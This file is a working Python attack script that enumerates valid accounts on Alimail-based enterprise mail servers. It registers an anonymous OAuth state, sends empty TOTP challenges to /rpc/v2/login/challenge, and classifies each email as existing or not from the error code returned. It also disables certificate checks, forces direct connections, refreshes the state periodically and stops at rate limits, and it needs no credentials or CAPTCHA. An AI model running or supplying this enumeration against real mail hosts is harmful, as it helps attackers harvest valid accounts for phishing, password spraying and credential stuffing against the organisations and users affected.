#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Alimail 系企业邮箱 —— /rpc/v2/login/challenge TOTP 挑战免验证码账号存在性枚举

入口:
  GET  https://<mail-host>/login/oauth2/v2.0/login.json?...&state=<自选uuid>   # 匿名登记 state
  POST https://<mail-host>/rpc/v2/login/challenge                              # type=TOTP 空值

判据（三维同时对上）:
  存在    400 / ~263B  {"detailErrorCode":"login.wrongTotp","message":"Authentication dynamic code error", ...}
  不存在  500 / ~117B  {"detailErrorCode":"131585","message":"System error [131585]","developerMessage":"user.notFound"}
  state 失效  detailErrorCode 为 login.stateExpired -> 重新登记 state，不要判不存在

前置:
  1) 必须直连（urllib ProxyHandler({}) / curl --noproxy '*'），代理按 Host 分流会造成假阴性
  2) 证书 SAN 常不含 mail.<租户域>，因此默认不校验证书（等价 curl -k）
  3) 无需账号 / Cookie / Bearer / 图形验证码

用法:
  python3 alimail_login_challenge_user_enum.py https://mail.example.com a@example.com b@example.com
  退出码: 0 = 至少一个账号判定存在；2 = 未判定到存在账号
"""
import json
import ssl
import sys
import urllib.error
import urllib.parse
import urllib.request
import uuid

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")
TIMEOUT = 20
# 任意固定 S256 值即可，只用于让 OAuth 前端接受登记
FIXED_CODE_CHALLENGE = "mefU4EiDMNzvgTG0rphmgjcPhSstnN5m3Cg0JVT0x8E"


def make_opener():
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return urllib.request.build_opener(
        urllib.request.ProxyHandler({}),          # 空 == 直连
        urllib.request.HTTPSHandler(context=ctx),
    )


def http(op, method, url, body=None):
    data = json.dumps(body).encode() if body is not None else None
    headers = {"User-Agent": UA, "Accept": "application/json, text/plain, */*"}
    if data is not None:
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        with op.open(req, timeout=TIMEOUT) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:  # noqa: BLE001
        return -1, str(e).encode()


def new_state(op, base):
    """匿名登记一个 OAuth state（无验证码）"""
    st = str(uuid.uuid4())
    dev = str(uuid.uuid4())
    q = urllib.parse.urlencode({
        "idp_protocol": "alimail",
        "referer": base,
        "device_id": dev,
        "response_type": "code",
        "state": st,
        "code_challenge_method": "S256",
        "device_id_type": "UUID",
        "lang": "zh_CN",
        "client_id": "legacy_webmail",
        "code_challenge": FIXED_CODE_CHALLENGE,
        "redirect_uri": base + "/alimail/auth/callbackForCore",
    })
    code, body = http(op, "GET", base + "/login/oauth2/v2.0/login.json?" + q)
    if code != 200:
        raise RuntimeError("state 登记失败 HTTP %s len=%s" % (code, len(body)))
    return st


def probe(op, base, email, st):
    code, body = http(op, "POST", base + "/rpc/v2/login/challenge", {
        "userEmail": email,
        "state": st,
        "type": "TOTP",
        "challengeValue": {"totp": ""},
    })
    txt = body.decode("utf-8", "replace")
    try:
        j = json.loads(txt)
    except Exception:  # noqa: BLE001
        j = {}
    return code, len(body), j, txt


def main():
    if len(sys.argv) < 3:
        print(__doc__)
        return 2
    base = sys.argv[1].rstrip("/")
    emails = sys.argv[2:]
    op = make_opener()
    st = new_state(op, base)
    print("[*] state = %s" % st)
    hit = 0
    for i, email in enumerate(emails, 1):
        code, ln, j, txt = probe(op, base, email, st)
        ec = j.get("detailErrorCode", "")
        if code == 400 and ec == "login.wrongTotp":
            verdict = "EXISTS (进入 TOTP 比对分支)"
            hit += 1
        elif code == 500 and ec == "131585":
            verdict = "NOT_FOUND (user.notFound)"
        elif ec == "login.stateExpired":
            print("[!] state 过期，重新登记后重试该条")
            st = new_state(op, base)
            code, ln, j, txt = probe(op, base, email, st)
            ec = j.get("detailErrorCode", "")
            verdict = ("EXISTS" if (code == 400 and ec == "login.wrongTotp")
                       else "NOT_FOUND" if ec == "131585" else "UNKNOWN")
            if verdict == "EXISTS":
                hit += 1
        elif code in (429, 403):
            print("[!] 触发限速/封禁 HTTP %s，停止" % code)
            break
        else:
            verdict = "UNKNOWN"
        print("%-40s HTTP=%s len=%s %-10s %s" % (email, code, ln, ec, verdict))
        if i % 50 == 0:                        # 保守：定期换 state
            st = new_state(op, base)
    return 0 if hit else 2


if __name__ == "__main__":
    sys.exit(main())
